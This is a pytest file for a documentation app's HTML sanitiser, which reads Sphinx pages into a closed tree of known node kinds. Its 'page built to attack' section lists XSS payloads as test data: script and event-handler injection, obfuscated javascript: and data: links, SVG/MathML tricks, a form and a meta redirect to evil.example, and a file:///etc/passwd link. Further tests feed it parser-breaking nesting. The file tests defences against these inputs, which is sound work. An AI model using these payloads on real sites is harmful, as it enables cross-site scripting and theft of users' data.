"""A page's markup as a tree of known kinds (ADR-045 I20).

The tree is what stands between a document and the origin that can sign, so
most of this file is one page built to attack, read whole and in pieces, and one
check, :func:`held`, that walks every node of whatever came out and holds it to
the closed lists of ``tree``.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from invariant.oracle.documents import tree
from invariant.oracle.documents.addresses import PageLinks, Site
from invariant.oracle.documents.tree import HAS, INLINE, KINDS, LEADS, Node, read

PNG = b"\x89PNG\r\n\x1a\n" + b"\0" * 20


@pytest.fixture
def links(tmp_path):
    """Billing's documents: two pages, one need, a picture and a drawing."""
    (tmp_path / "chart.png").write_bytes(PNG)
    (tmp_path / "chart.svg").write_text("<svg onload='x()'/>", encoding="utf-8")
    site = Site({"index.html": "index", "design/invoice.html": "design/invoice"},
                {"DEC_1": "design/invoice"}, tmp_path, "_images", lambda name, data: None)
    return PageLinks(site, "design/invoice.html")


#: What each kind may hold; ``None`` is a text alone.
BLOCKS = KINDS - INLINE - {"item", "row", "cell", "term", "meaning"}
MAY_HOLD = {
    **{kind: BLOCKS for kind in ("section", "need", "note", "quote", "footnote")},
    **{kind: INLINE for kind in ("heading", "paragraph", "term", "strong", "emphasis", "literal",
                                 "link", "superscript", "subscript")},
    **{kind: BLOCKS | INLINE for kind in ("item", "cell", "meaning")},
    "list": {"item"}, "table": {"row", "paragraph"}, "row": {"cell"},
    "terms": {"term", "meaning"},
    **{kind: set() for kind in ("text", "image", "break", "rule", "code", "diagram")},
}
#: What an attribute may say. Everything else in the tree is a text.
SAYS = {
    "level": lambda v: v in "123456", "title": "yes".__eq__, "ordered": "yes".__eq__,
    "head": "yes".__eq__, "start": str.isdigit, "columns": str.isdigit, "rows": str.isdigit,
    "numbering": lambda v: v in tree._NUMBERINGS, "tone": lambda v: v in tree._TONES,
    "language": lambda v: v.replace("+", "").replace("-", "").isalnum(),
    "leads": lambda v: v in LEADS,
    "address": lambda v: v.lower().startswith(("https://", "http://", "mailto:")),
    "page": lambda v: v in ("index", "design/invoice"),
    "need": "DEC_1".__eq__,
    "place": lambda v: " " not in v and v.isprintable(),
    "places": lambda v: all(p.isprintable() for p in v.split(" ")),
    **dict.fromkeys(("image", "dark"),
                    lambda v: v.partition(".")[0].isalnum() and v.endswith((".png", ".jpg"))),
    "undrawn": lambda v: v in tree.UNDRAWN,
}


def held(body: tree.Body) -> Node:
    """The body's tree, every node of it one the app knows how to draw."""
    assert set(MAY_HOLD) == set(HAS) == KINDS
    levels = [(body.tree, 1)]
    while levels:
        node, level = levels.pop()
        assert type(node) is Node and node.kind in KINDS
        assert level <= tree.MAX_DEPTH + 5
        assert node.text is None or (type(node.text) is str and not node.nodes)
        assert (node.text is not None) or node.kind not in ("text", "code", "diagram")
        assert set(node.has) <= HAS[node.kind]
        for name, value in node.has.items():
            assert type(value) is str and SAYS[name](value), (node.kind, name, value)
        for child in node.nodes:
            assert child.kind in MAY_HOLD[node.kind], (node.kind, child.kind)
            levels.append((child, level + 1))
    assert set(body.dropped) <= set(tree.DROPPED)
    plain = json.loads(json.dumps(body.tree.to_plain()))
    assert Node.from_plain(plain) == body.tree
    return body.tree


def shape(node: Node):
    """A node as short as it reads in a test."""
    has = {k: v for k, v in node.has.items()}
    said = node.text if node.text is not None else [shape(n) for n in node.nodes]
    return (node.kind, has, said) if has else (node.kind, said)


def of(markup, links):
    return [shape(node) for node in held(read(markup, links)).nodes]


# -- what Sphinx writes --------------------------------------------------------


def test_a_section_with_its_heading_and_a_paragraph(links):
    assert of("""<section id="invoice"><span id="old-name"></span>
      <h1>Invoice<a class="headerlink" href="#invoice" title="Link">¶</a></h1>
      <p>An <em>invoice</em> is
      <code class="docutils literal notranslate"><span class="pre">sent</span> <span
      class="pre">once</span></code>.</p></section>""", links) == [
        ("section", {"places": "invoice"}, [
            ("heading", {"level": "1", "places": "old-name"}, "Invoice"),
            ("paragraph", [("text", "An "), ("emphasis", "invoice"), ("text", " is "),
                           ("literal", "sent once"), ("text", ".")])])]


def test_lists_terms_and_a_quote(links):
    assert of("""<ul class="simple"><li><p>One</p></li><li><p>Two</p><ul><li>Deep</li></ul></li></ul>
      <ol class="loweralpha simple" start="3"><li><p>c</p></li></ol>
      <dl><dt>Net</dt><dd><p>Before tax</p></dd></dl>
      <blockquote><div><p>Said</p></div></blockquote><hr/>""", links) == [
        ("list", [("item", "One"),
                  ("item", [("paragraph", "Two"), ("list", [("item", "Deep")])])]),
        ("list", {"ordered": "yes", "start": "3", "numbering": "loweralpha"}, [("item", "c")]),
        ("terms", [("term", "Net"), ("meaning", "Before tax")]),
        ("quote", [("paragraph", "Said")]), ("rule", [])]


def test_a_table_with_its_title_its_head_and_a_wide_cell(links):
    assert of("""<table class="docutils"><caption><span class="caption-text">Rates</span></caption>
      <colgroup><col style="width: 9%"/></colgroup>
      <thead><tr class="row-odd"><th class="head"><p>Land</p></th><th>Rate</th></tr></thead>
      <tbody><tr><td colspan="2"><p><strong>none</strong></p></td></tr></tbody></table>""",
              links) == [
        ("table", [("paragraph", {"title": "yes"}, "Rates"),
                   ("row", [("cell", {"head": "yes"}, "Land"), ("cell", {"head": "yes"}, "Rate")]),
                   ("row", [("cell", {"columns": "2"}, [("strong", "none")])])])]


@pytest.mark.parametrize("markup", [
    ('<div class="highlight-python notranslate"><div class="highlight"><pre><span></span>'
    '<span class="k">def</span> pay():\n    <span class="k">pass</span>\n</pre></div></div>'),
    ('<div class="highlight-python"><table class="highlighttable"><tr><td class="linenos"><pre>1\n2'
    '</pre></td><td class="code"><div><pre>def pay():\n    pass\n</pre></div></td></tr></table></div>'),
    ('<div class="highlight-python"><pre><span class="linenos">1</span>def pay():\n'
    '<span class="linenos">2</span>    pass</pre></div>'),
])
def test_a_listing_keeps_its_lines_and_its_language_and_no_numbers(markup, links):
    assert of(markup, links) == [("code", {"language": "python"}, "def pay():\n    pass")]


def test_the_language_ends_with_its_listing_and_default_is_none(links):
    assert of('<div class="highlight-default"><pre>a</pre></div>'
              '<div class="highlight-c++"><pre>b</pre></div><pre>c</pre>', links) == [
        ("code", "a"), ("code", {"language": "c++"}, "b"), ("code", "c")]


def test_a_listings_title(links):
    assert of('<div class="literal-block-wrapper"><div class="code-block-caption"><span '
              'class="caption-text">pay.py</span></div><pre>x</pre></div>', links) == [
        ("paragraph", {"title": "yes"}, "pay.py"), ("code", "x")]


def test_a_note_and_a_footnote(links):
    assert of('<div class="admonition warning"><p class="admonition-title">Warning</p>'
              '<p>Twice.</p></div><aside class="topic"><p class="topic-title">Aside</p>x</aside>'
              '<aside class="footnote-list"><aside class="footnote" id="f1" role="doc-footnote">'
              '<span class="label">[1]</span><p>Really.</p></aside></aside>', links) == [
        ("note", {"tone": "warning"}, [("paragraph", {"title": "yes"}, "Warning"),
                                       ("paragraph", "Twice.")]),
        ("note", {"tone": "note"}, [("paragraph", {"title": "yes"}, "Aside"), ("paragraph", "x")]),
        ("footnote", {"places": "f1"}, [("paragraph", "[1]"), ("paragraph", "Really.")])]


NEED = """<div class="need_container docutils container" id="SNCB-0a1b">
<table class="need needs_grid_simple needs_type_dec docutils" id="DEC_1"><tbody>
<tr class="need head"><td class="need head"><div class="line-block"><div class="line">Decision:
 One bill <svg><circle/></svg></div></div></td></tr>
<tr class="need meta"><td class="need meta">status: accepted</td></tr>
<tr class="need content"><td class="need content" colspan="1">%s</td></tr>
</tbody></table></div>"""


def test_a_need_is_drawn_from_the_needs_and_only_its_text_is_read(links):
    body = read(NEED % "<p>One bill a month.</p><table><tr><td>a</td></tr></table>", links)
    assert [shape(n) for n in held(body).nodes] == [
        ("need", {"need": "DEC_1", "places": "DEC_1"},
         [("paragraph", "One bill a month."), ("table", [("row", [("cell", "a")])])])]
    assert body.dropped == {}
    assert of(NEED % "", links) == [("need", {"need": "DEC_1", "places": "DEC_1"}, [])]


def test_a_table_that_only_looks_like_a_need_is_a_table(links):
    assert of('<table class="need" id="DEC_9"><tr class="need head"><td>x</td></tr></table>',
              links) == [("table", {"places": "DEC_9"}, [("row", [("cell", "x")])])]


def test_diagrams_say_their_source_and_the_picture_made_of_it(links):
    source = "\n        flowchart LR\n  a --&gt; b\n    "
    chart, = (n.has["image"] for n in read('<img src="../_images/chart.png">', links).tree.walk()
              if "image" in n.has)
    assert of(f'<pre class="mermaid">{source}</pre><div class="mermaid">x</div>'
              '<p class="plantuml"><img src="../_images/chart.png" alt="@startuml&#10;a -&gt; b"/></p>',
              links) == [
        ("diagram", {"language": "mermaid"}, "        flowchart LR\n  a --> b\n    "),
        ("diagram", {"language": "mermaid"}, "x"),
        ("diagram", {"language": "plantuml", "image": chart}, "@startuml\na -> b")]


def test_a_drawing_made_once_a_palette_has_both_and_one_that_was_not_says_why(links, tmp_path):
    (tmp_path / "night.png").write_bytes(PNG + b"night")
    node, = held(read(
        '<div class="plantuml" id="d1"><img class="light" src="../_images/chart.png" alt="a -&gt; b">'
        '<img class="dark" src="../_images/night.png" alt="a -&gt; b"></div>', links)).nodes
    assert (node.text, node.has["language"], node.places) == ("a -> b", "plantuml", ("d1",))
    assert node.has["image"] != node.has["dark"]
    for why in (*tree.UNDRAWN, "javascript:x()"):
        node, = held(read(f'<div class="plantuml" data-undrawn="{why}"><pre>a -&gt; b\nb</pre></div>',
                          links)).nodes
        assert node.text == "a -> b\nb" and "image" not in node.has
        assert node.has.get("undrawn") == (why if why in tree.UNDRAWN else None)


def test_what_stands_high_or_low_stays_there(links):
    assert of("<p>x<sup>2</sup> H<sub>2</sub>O</p>", links) == [
        ("paragraph", [("text", "x"), ("superscript", "2"), ("text", " H"), ("subscript", "2"),
                       ("text", "O")])]


def test_a_task_box_is_a_mark_in_the_text_and_no_input(links):
    body = read('<ul class="contains-task-list"><li><input class="task-list-item-checkbox" checked '
                'disabled type="CHECKBOX" onclick="steal()"> Sent</li><li><p><input type="checkbox">'
                ' Paid</p></li></ul><p><input type="text" value="gone">x</p>', links)
    assert [shape(n) for n in held(body).nodes] == [
        ("list", [("item", "\u2611 Sent"), ("item", "\u2610 Paid")]), ("paragraph", "x")]
    assert body.dropped == {"form": 1}


def test_a_figure_shows_its_picture_and_says_its_title(links):
    body = read('<figure id="fig"><img alt="Sums" src="../_images/chart.png" width="9"/>'
                '<figcaption><p><span class="caption-text">The sums</span></p></figcaption></figure>',
                links)
    picture, title = held(body).nodes
    assert (picture.nodes[0].kind, picture.nodes[0].text) == ("image", "Sums")
    assert shape(title)[1:] == ({"places": "fig", "title": "yes"}, "The sums")


def test_a_picture_that_is_not_shown_keeps_its_words_and_is_counted(links):
    body = read('<p><img src="../_images/chart.svg" alt="A drawing">'
                '<img src="https://pics.example/x.png"><img src="data:image/png;base64,AA=="></p>', links)
    assert [(n.kind, n.text, dict(n.has)) for n in held(body).nodes[0].nodes] == [
        ("image", "A drawing", {}), ("image", None, {}), ("image", None, {})]
    assert body.dropped == {"picture": 3}


def test_a_line_block_breaks_its_lines(links):
    assert of('<div class="line-block"><div class="line">Billing</div><div class="line">Bonn</div>'
              '</div><p>a<br>b</p>', links) == [
        ("paragraph", [("text", "Billing"), ("break", []), ("text", "Bonn")]),
        ("paragraph", [("text", "a"), ("break", []), ("text", "b")])]


def test_places_are_kept_once_and_go_to_the_block_they_stand_before(links):
    body = read('<section id="a"><span id="b"></span><p id="c">x<span id="d"></span></p>'
                '<p id="a">y</p><p id="two words">z</p><span id="end"></span></section>', links)
    section = held(body).nodes[0]
    assert section.places == ("a", "end")
    assert [n.places for n in section.nodes] == [("b", "c", "d"), (), ()]


# -- a page built to attack ----------------------------------------------------

HANDLERS = 'onclick="steal()" ONLOAD=steal() onerror=\'steal()\' style="x:expression(steal())" ' \
           'srcdoc="<script>steal()</script>" formaction="javascript:steal()"'
#: ``plaintext`` has a test of its own: what follows it is no markup any more.
ELEMENTS = sorted((set(tree._KIND_OF) | tree._GROUPS | {"br", "hr", "img", "blink", "x-widget"})
                  - {"plaintext"})

ATTACK = {
    "scripts": "<p>seen 1</p><script>steal()</script><SCRIPT SRC=//evil.example/x.js></SCRIPT>"
               "<script\n>steal()</script\t\n><scr<script>ipt>seen</script><p>seen 2</p>",
    "handlers": "".join(f"<{name} {HANDLERS} class=\"x y\" title='steal()'>seen {name}</{name}>"
                        for name in ELEMENTS),
    "frames": '<iframe src="javascript:steal()"></iframe><object data="x.swf">steal()</object>'
              '<embed src="x"><frameset><frame src="x"></frameset><p>seen 3</p>',
    "styles": "<style>@import 'https://evil.example';</style><link rel=stylesheet href=//evil.example>"
              '<p style="background:url(javascript:steal())">seen 4</p>',
    "links": "".join(f'<p><a href="{address}">seen link</a></p>' for address in (
        "javascript:steal()", "JaVaScRiPt:steal()", " \t\n javascript:steal()",
        "java\tscript:steal()", "java&#10;script:steal()", "&#106;&#x61;vascript:steal()",
        "javascript&colon;steal()", "\x01javascript:steal()", "&#1;javascript:steal()",
        "\u00a0javascript:steal()", "data:text/html,<script>steal()</script>",
        "DATA:text/html;base64,PHNjcmlwdD4=", "vbscript:steal()", "file:///etc/passwd",
        "blob:https://x/1", "//evil.example/x", "\\\\evil.example\\x", "/\\evil.example",
        "https:evil.example", "https:///evil", "http://[bad", "https://bank.example@evil.example/",
        "https://evil.example\\@bank.example/", "view-source:x", "../../../etc/passwd",
        "invariant://open", "jav&#x09;ascript:steal()", "&NewLine;javascript:steal()")),
    "drawings": '<svg onload="steal()"><script>steal()</script><a xlink:href="javascript:steal()">'
                "<text>steal()</text></a><foreignObject><p>steal()</p></foreignObject></svg>"
                '<math><mtext><table><mglyph><style><img src=x onerror="steal()"></style></mglyph>'
                "</table></mtext><annotation-xml encoding='text/html'><script>steal()</script>"
                "</annotation-xml></math><p>seen 5</p>",
    "forms": '<form action="https://evil.example"><input name="pin" autofocus onfocus="steal()">'
             "<textarea>steal()</textarea><button formaction=x>steal()</button></form><p>seen 6</p>",
    "heads": '<meta http-equiv="refresh" content="0;url=https://evil.example">'
             '<base href="https://evil.example/"><title>steal()</title><p>seen 7</p>',
    "comments": "<!-- <script>steal()</script> --><!--><p>seen 8</p><![CDATA[<b>]]><?php steal()?>"
                "<!DOCTYPE x [<!ENTITY y 'z'>]><p>seen 9</p>",
    "misnested": "<b><i>seen 10</b></i><table><tr><li>seen 11<td>seen 12</table></p></div></section>"
                 "<ul>seen 13<p>seen 14<tr>seen 15</ul><td>seen 16<dt>seen 17<h1><p>seen 18"
                 "<a href=index.html><table><tr><td><a href=index.html>seen 19",
    "order": "<p>seen 20 \u202eevil\u202c \u2066x\u2069 \x00\x07\x1b[2J</p>",
}


@pytest.mark.parametrize("attack", ATTACK)
def test_an_attack_shows_its_text_and_carries_nothing_that_runs(attack, links):
    body = read(ATTACK[attack], links)
    held(body)
    said = body.tree.words()
    assert "seen" in said
    assert "steal" not in said and "steal" not in json.dumps(body.tree.to_plain())
    assert "evil.example" not in json.dumps(body.tree.to_plain())


def test_the_whole_attack_on_one_page(links):
    """Every piece at once, in a need, with every number of ``seen`` there."""
    body = read(NEED % "".join(ATTACK.values()), links)
    held(body)
    said = body.tree.words()
    assert [n for n in range(1, 21) if f"seen {n}" not in said] == []
    assert "steal" not in json.dumps(body.tree.to_plain())
    assert set(tree.DROPPED) - set(body.dropped) <= {"media"}


def test_every_element_known_or_not_keeps_the_words_in_it(links):
    said = read(ATTACK["handlers"], links).tree.words()
    void = tree._VOID
    assert [n for n in ELEMENTS if n not in void and f"seen {n}" not in said] == []
    assert read("<blink>a</blink><x-widget>b</x-widget><u>c</u>", links).unknown == {
        "blink": 1, "x-widget": 1}


def test_markup_that_is_a_text_stays_a_text(links):
    node, = held(read("<plaintext><script>x()</script><b onclick=y()>", links)).nodes
    assert node.kind == "code" and node.text.startswith("<script>x()</script>")
    assert of("<p>&lt;script&gt;x()&lt;/script&gt;</p>", links) == [
        ("paragraph", "<script>x()</script>")]


def test_no_bad_address_becomes_a_link_that_leads_somewhere(links):
    body = read(ATTACK["links"], links)
    leads = [n.has for n in body.tree.walk() if n.kind == "link"]
    assert len(leads) == ATTACK["links"].count("<a ")
    assert {has["leads"] for has in leads} == {"nowhere"} and all(len(h) == 1 for h in leads)
    assert body.dropped["address"] == len(leads)


def test_what_goes_goes_with_all_it_holds_and_is_counted_once(links):
    body = read("<div><svg><div>gone</div><svg>gone</svg>gone</svg>stays<form><p>gone</form></div>",
                links)
    assert held(body).words() == "stays"
    assert body.dropped == {"drawing": 1, "form": 1}


def test_what_is_left_open_hides_nothing_after_the_element_around_it(links):
    body = read("<section><div><svg><g>gone</div><p>after</p></section><p>more</p>", links)
    assert held(body).words() == "after more"
    assert read("<p>before</p><script>gone", links).tree.words() == "before"
    assert read("<p>a</p><div", links).tree.words() == "a"


# -- pages made to break the reader --------------------------------------------


@pytest.mark.parametrize("element", ["div", "b", "ul><li", "blockquote", "table><tr><td", "section",
                                     "x-y", "svg", "span class=line-block"])
def test_a_page_nested_very_deep_keeps_its_text(element, links):
    names = [part.split()[0] for part in element.split("><")]
    deep = 20_000
    markup = (f"<{element}>" * deep + "bottom"
              + "".join(f"</{name}>" for name in reversed(names)) * deep + "<p>after</p>")
    body = read(markup, links)
    said = held(body).words()
    assert "after" in said and ("bottom" in said) is (element != "svg")


@pytest.mark.parametrize("markup", ["</b>" * 200_000, "<p><b>" * 50_000, "<li>" * 50_000,
                                    "<a href=index.html>x" * 20_000, "<b></i>" * 100_000])
def test_a_page_of_loose_tags_is_read_in_its_length(markup, links):
    held(read(markup + "<p>end</p>", links))


def test_very_long_attributes_are_not_kept(links):
    long = "x" * 1_000_000
    body = read(f'<p id="{long}" class="{long}" title="{long}">a <a href="https://x.example/{long}">b'
                f'</a> <a href="#{long}">c</a></p><table><tr><td colspan="{"9" * 500_000}">d</td></tr>'
                f'</table><div class="highlight-{long}"><pre>e</pre></div><{long}>f</{long}>', links)
    assert len(json.dumps(held(body).to_plain())) < 2000
    assert body.tree.words() == "a b c d e f"
    assert all(len(name) <= 30 for name in body.unknown)


def test_a_broken_character_does_not_stop_a_page_from_being_written(links):
    body = read('<p id="&#xD800;">a\ud800b</p><img alt="\udfff">', links)
    json.dumps(held(body).to_plain(), ensure_ascii=False).encode("utf-8")
    assert "a" in body.tree.words()


# -- the lists themselves ------------------------------------------------------


def test_the_lists_are_closed_and_every_kind_can_be_reached(links):
    """No kind is only declared: this page has each, and nothing else."""
    page = ("<section><h2>h</h2><p>a <b>b</b><i>c</i><code>d</code><a href='#x'>e</a>"
            "<img src='../_images/chart.png'><br>f<sup>1</sup><sub>2</sub></p><ul><li>g</li></ul><dl><dt>h<dd>i</dl>"
            "<table><tr><td>j</table><pre>k</pre><blockquote>l</blockquote><hr>"
            "<div class='admonition'>m</div><div class='mermaid'>n</div>"
            "<div class='footnote'>o</div>" + NEED % "p" + "</section>")
    assert {node.kind for node in held(read(page, links)).walk()} == KINDS


def test_the_module_searches_no_markup_with_patterns():
    source = Path(tree.__file__).read_text(encoding="utf-8")
    assert "import re\n" not in source and "HTMLParser" in source
